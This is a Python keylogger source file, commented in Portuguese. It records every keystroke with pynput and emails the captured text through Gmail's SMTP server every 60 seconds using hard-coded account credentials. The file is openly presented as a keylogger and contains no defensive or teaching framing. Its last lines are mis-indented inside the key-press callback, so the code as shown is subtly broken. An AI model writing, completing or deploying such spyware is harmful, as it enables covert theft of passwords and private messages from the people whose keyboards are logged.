# Importações necessárias para o keylogger
from pynput import keyboard  # Biblioteca para capturar eventos de teclado
import smtplib  # Protocolo para envio de emails
from email.mime.text import MIMEText  # Para criar mensagens de email em texto
from threading import Timer  # Para agendar envios periódicos de email

# Conjunto de teclas de modificação e sistema a serem ignoradas
# (Shift, Ctrl, Alt, Caps Lock, etc. - não são caracteres relevantes)
IGNORAR = {
    keyboard.Key.shift, keyboard.Key.shift_r,
    keyboard.Key.ctrl_l, keyboard.Key.ctrl_r,
    keyboard.Key.alt_l, keyboard.Key.alt_r,
    keyboard.Key.caps_lock, keyboard.Key.cmd,
    keyboard.Key.num_lock,
}

# Dicionário que mapeia teclas especiais para suas representações em texto
# Converte teclas como Enter, Tab, etc. em strings legíveis
MAPA_TECLAS = {
    keyboard.Key.space: " ",
    keyboard.Key.enter: "\n",
    keyboard.Key.tab: "\t",
    keyboard.Key.backspace: "[BACKSPACE]",
    keyboard.Key.delete: "[DELETE]",
    keyboard.Key.esc: "[ESC]",
}

# Configuração de credenciais de email para envio dos logs
# EMAIL_ORIGIN: email que envia o log (deve ter autenticação 2FA desativada)
# EMAIL_DESTINATION: email que recebe o log capturado
# EMAIL_PASSWORD: senha de app (ou senha da conta Gmail)
EMAIL_ORIGIN = "teste@gmail.com"
EMAIL_DESTINATION = "teste@gmail.com"
EMAIL_PASSWORD = "?????????????????????"

# Variável global para armazenar o buffer de teclado até o envio
log = ""

# Função que envia o log coletado por email e agenda próximo envio
def enviar_email():
    global log
    # Verifica se há log pendente
    if log:
        # Cria mensagem de email com o conteúdo do log
        msg = MIMEText(log)
        msg['Subject'] = 'Dados capturados pelo keylogger Log'
        msg['From'] = EMAIL_ORIGIN
        msg['To'] = EMAIL_DESTINATION

        try:
            # Conecta ao servidor SMTP do Gmail (porta 587 para TLS)
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()  # Ativa criptografia TLS
            server.login(EMAIL_ORIGIN, EMAIL_PASSWORD)  # Autentica
            server.send_message(msg)  # Envia a mensagem
            server.quit()
            print("Email enviado com sucesso!")
            log = ""  # Limpa o log após envio
        except Exception as e:
            print(f"Erro ao enviar o email: {e}")
                
    Timer(60, enviar_email).start()  # Enviar a cada 60 segundos
    
# Função callback executada a cada tecla pressionada
def on_press(key):
    global log
    conteudo = ""
    try:
        # Tenta obter o caractere da tecla (letras e números padrão)
        if hasattr(key, 'char') and key.char is not None:
            conteudo = key.char
        # Trata teclas do teclado numérico (Numpad) que vêm como <96>, <97>, etc.
        # vk 96-105 são as teclas 0-9 do numpad
        elif hasattr(key, 'vk') and 96 <= key.vk <= 105:
            conteudo = str(key.vk - 96)
        # Verifica se é uma tecla mapeada (Espaço, Enter, Tab, etc.)
        elif key in MAPA_TECLAS:
            conteudo = MAPA_TECLAS[key]
        # Ignora teclas de sistema/modificação (Shift, Ctrl, Alt, etc.)
        elif key in IGNORAR:
            return
        # Qualquer outra tecla especial não mapeada é registrada entre colchetes
        else:
            conteudo = f"[{key}]"
        
        log += conteudo  # Adiciona o conteúdo da tecla ao log
            
    except Exception as e:
        print(f"Erro ao processar tecla: {e}")
    
    # Inicia o agendamento primeiro
    enviar_email()
    
    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()  # Mantém o listener ativo indefinidamente (bloqueante)
    